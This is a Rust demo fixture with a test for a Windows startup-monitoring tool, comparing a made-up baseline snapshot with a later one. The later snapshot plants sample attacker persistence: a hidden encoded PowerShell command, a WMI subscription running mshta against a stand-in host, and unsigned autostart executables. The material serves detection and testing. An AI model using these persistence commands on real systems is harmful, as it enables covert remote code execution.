//! A made-up computer for `bootwatch demo`: a baseline and a later check, showing each kind
//! of change. Nothing is read from this computer.

use crate::model::{Entry, FileInfo, Kind, SNAPSHOT_SCHEMA, Signature, Snapshot, WINDOWS_KINDS};

fn file(path: &str, sha: &str, sig: Signature) -> Option<FileInfo> {
    Some(FileInfo {
        path: path.into(),
        exists: true,
        size: Some(1_048_576),
        modified: Some("2026-11-02T10:00:00Z".into()),
        sha256: Some(sha.repeat(64 / sha.len())),
        signature: sig,
        problem: None,
        world_writable: false,
        original_name: None,
        mode: None,
    })
}

fn signed(by: &str) -> Signature {
    Signature::Signed {
        by: by.into(),
        catalog: false,
    }
}

fn entry(
    kind: Kind,
    location: &str,
    name: &str,
    command: &str,
    detail: Option<&str>,
    f: Option<FileInfo>,
) -> Entry {
    Entry {
        kind,
        location: location.into(),
        name: name.into(),
        command: command.into(),
        detail: detail.map(String::from),
        file: f,
        definition: None,
    }
}

const HKCU_RUN: &str = r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run";
const HKLM_RUN: &str = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run";
const SERVICES: &str = r"HKLM\SYSTEM\CurrentControlSet\Services";

fn snapshot(at: &str, entries: Vec<Entry>) -> Snapshot {
    Snapshot {
        schema: SNAPSHOT_SCHEMA,
        tool: "bootwatch".into(),
        version: env!("CARGO_PKG_VERSION").into(),
        os: "windows".into(),
        scope: "this computer".into(),
        collected_at: at.into(),
        elevated: true,
        entries,
        gaps: Vec::new(),
        sources: Some(WINDOWS_KINDS.to_vec()),
        incomplete: Vec::new(),
    }
}

/// (baseline, now)
pub fn snapshots() -> (Snapshot, Snapshot) {
    let defender = entry(
        Kind::Service,
        SERVICES,
        "WinDefend",
        r#""C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25110.5-0\MsMpEng.exe""#,
        Some("starts automatic; runs as LocalSystem"),
        file(
            r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25110.5-0\MsMpEng.exe",
            "a1",
            signed("Microsoft Windows"),
        ),
    );
    let chat_old = entry(
        Kind::Run,
        HKCU_RUN,
        "ChatApp",
        r#""C:\Users\demo\AppData\Local\ChatApp\chat.exe" --minimized"#,
        None,
        file(
            r"C:\Users\demo\AppData\Local\ChatApp\chat.exe",
            "c1",
            signed("Chat Example Ltd"),
        ),
    );
    let mut chat_new = chat_old.clone();
    chat_new.file = file(
        r"C:\Users\demo\AppData\Local\ChatApp\chat.exe",
        "c2",
        signed("Chat Example Ltd"),
    );
    let backup_old = entry(
        Kind::Task,
        r"Task Scheduler \Vendor",
        "NightlyBackup",
        r#""C:\Program Files\Backup\backup.exe" /nightly"#,
        Some("on a schedule; runs as SYSTEM"),
        file(
            r"C:\Program Files\Backup\backup.exe",
            "b1",
            signed("Backup Example Inc"),
        ),
    );
    let mut backup_new = backup_old.clone();
    backup_new.command = r#""C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA="#.into();
    backup_new.file = file(
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "p1",
        signed("Microsoft Windows"),
    );
    let printer = entry(
        Kind::Run,
        HKLM_RUN,
        "PrinterTray",
        r#""C:\Program Files\Printer\tray.exe""#,
        None,
        file(
            r"C:\Program Files\Printer\tray.exe",
            "d1",
            signed("Printer Example Co"),
        ),
    );
    let updater = entry(
        Kind::Run,
        HKCU_RUN,
        "SystemHelper",
        r"C:\Users\demo\AppData\Local\Temp\sysh\svchelper.exe",
        None,
        file(
            r"C:\Users\demo\AppData\Local\Temp\sysh\svchelper.exe",
            "e1",
            Signature::Unsigned,
        ),
    );
    let service = entry(
        Kind::Service,
        SERVICES,
        "UpdateCoreSvc",
        r"C:\Users\Public\Libraries\ucore.exe",
        Some("starts automatic; runs as LocalSystem"),
        file(
            r"C:\Users\Public\Libraries\ucore.exe",
            "f1",
            Signature::Unsigned,
        ),
    );
    let mut wmi = entry(
        Kind::WmiSubscription,
        r"WMI root\subscription",
        "WinUpdateCheck",
        r"C:\Windows\System32\mshta.exe http://updates.example.net/c.hta",
        Some(
            "CommandLineEventConsumer; runs as SYSTEM; when: SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' (filter WinUpdateCheck)",
        ),
        file(
            r"C:\Windows\System32\mshta.exe",
            "m1",
            signed("Microsoft Windows"),
        ),
    );
    wmi.definition = Some("9f".repeat(32));
    let baseline = snapshot(
        "2026-11-02T09:00:00Z",
        vec![defender.clone(), chat_old, backup_old, printer],
    );
    let now = snapshot(
        "2026-12-12T09:00:00Z",
        vec![defender, chat_new, backup_new, updater, service, wmi],
    );
    (baseline, now)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::assess::{ChangeKind, diff};

    #[test]
    fn the_demo_shows_every_kind_of_change() {
        let (a, b) = snapshots();
        let d = diff(&a, &b);
        for k in [
            ChangeKind::New,
            ChangeKind::Changed,
            ChangeKind::Removed,
            ChangeKind::Updated,
        ] {
            assert!(d.count(k) > 0, "{k:?}");
        }
        assert!(
            d.changes
                .iter()
                .any(|c| c.flags.iter().any(|f| f.contains("encoded")))
        );
        let wmi = d
            .changes
            .iter()
            .find(|c| c.entry.kind == Kind::WmiSubscription)
            .unwrap();
        assert_eq!(wmi.change, ChangeKind::New);
        assert!(wmi.flags.iter().any(|f| f.contains("persistence")));
        assert!(wmi.flags.iter().any(|f| f.contains("script host")));
        assert!(d.notes.is_empty(), "{:?}", d.notes);
    }
}
